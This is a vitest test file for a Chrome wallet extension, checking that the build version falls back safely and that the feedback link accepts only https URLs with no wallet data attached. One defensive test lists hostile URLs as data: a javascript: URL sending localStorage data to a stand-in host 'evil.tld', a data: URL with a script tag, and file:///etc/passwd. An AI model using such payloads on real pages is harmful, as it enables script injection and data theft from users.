/**
 * Build identity + feedback channel (phases.md 1.8.3).
 *
 * 🔒 The load-bearing tests here are the two NEGATIVE ones: a non-https feedback URL yields no
 * link (an href in the popup is a navigation primitive on a vault-bearing surface), and the URL
 * is returned byte-for-byte with nothing of the wallet's attached. Everything else is plumbing.
 */
import { afterEach, describe, expect, it, vi } from 'vitest';
import { appVersion, feedbackUrl } from './app';

/** Stands in for the extension runtime; `getManifest()` needs no permission, hence no stub for one. */
function stubManifest(version: unknown): void {
  vi.stubGlobal('chrome', { runtime: { getManifest: () => ({ version }) } });
}

afterEach(() => {
  vi.unstubAllGlobals();
  vi.unstubAllEnvs();
});

describe('appVersion', () => {
  it('reports the SHIPPED manifest version — the build Chrome actually installed (ADR-003)', () => {
    stubManifest('0.1.2');
    expect(appVersion()).toBe('0.1.2');
  });

  it('falls back to a dev marker outside an extension host (vitest, node)', () => {
    // `chrome` is simply absent here — no stubGlobal call.
    expect(appVersion()).toBe('0.0.0-dev');
  });

  it('falls back rather than rendering an empty version — a blank build number reads as a bug', () => {
    stubManifest('   ');
    expect(appVersion()).toBe('0.0.0-dev');
    stubManifest(undefined);
    expect(appVersion()).toBe('0.0.0-dev');
  });

  it('survives a runtime without getManifest instead of throwing inside Settings', () => {
    vi.stubGlobal('chrome', { runtime: {} });
    expect(appVersion()).toBe('0.0.0-dev');
  });
});

describe('feedbackUrl', () => {
  it('is undefined when unconfigured — the About block then renders NO link, never a dead one', () => {
    vi.stubEnv('VITE_FEEDBACK_URL', '');
    expect(feedbackUrl()).toBeUndefined();
  });

  it('accepts a configured https destination', () => {
    vi.stubEnv('VITE_FEEDBACK_URL', 'https://qnovaa.com/feedback');
    expect(feedbackUrl()).toBe('https://qnovaa.com/feedback');
  });

  it('tolerates whitespace from a hand-edited .env', () => {
    vi.stubEnv('VITE_FEEDBACK_URL', '  https://t.me/+qnovaabeta  ');
    expect(feedbackUrl()).toBe('https://t.me/+qnovaabeta');
  });

  it('🔒 rejects every non-https scheme — an href here is script execution waiting to happen', () => {
    for (const hostile of [
      'javascript:fetch("https://evil.tld?v="+localStorage.length)',
      'data:text/html,<script>alert(1)</script>',
      'http://qnovaa.com/feedback',
      'file:///etc/passwd',
      'chrome-extension://abc/popup.html',
    ]) {
      vi.stubEnv('VITE_FEEDBACK_URL', hostile);
      expect(feedbackUrl(), `${hostile} produced a link`).toBeUndefined();
    }
  });

  it('🔒 rejects an unparseable value instead of handing a garbage href to the DOM', () => {
    vi.stubEnv('VITE_FEEDBACK_URL', 'not a url at all');
    expect(feedbackUrl()).toBeUndefined();
  });

  it('🔒 carries NOTHING of the wallet: the URL comes back exactly as configured (SECURITY.md A7)', () => {
    // The real guarantee is a call-site one — Settings renders this string verbatim. This pins the
    // half that lives here: the module never enriches the URL with anything it could know.
    const configured = 'https://qnovaa.com/feedback';
    vi.stubEnv('VITE_FEEDBACK_URL', configured);
    stubManifest('0.1.2');

    const url = feedbackUrl();
    expect(url).toBe(configured);
    expect(new URL(url ?? '').search, 'a query string appeared from somewhere').toBe('');
  });
});
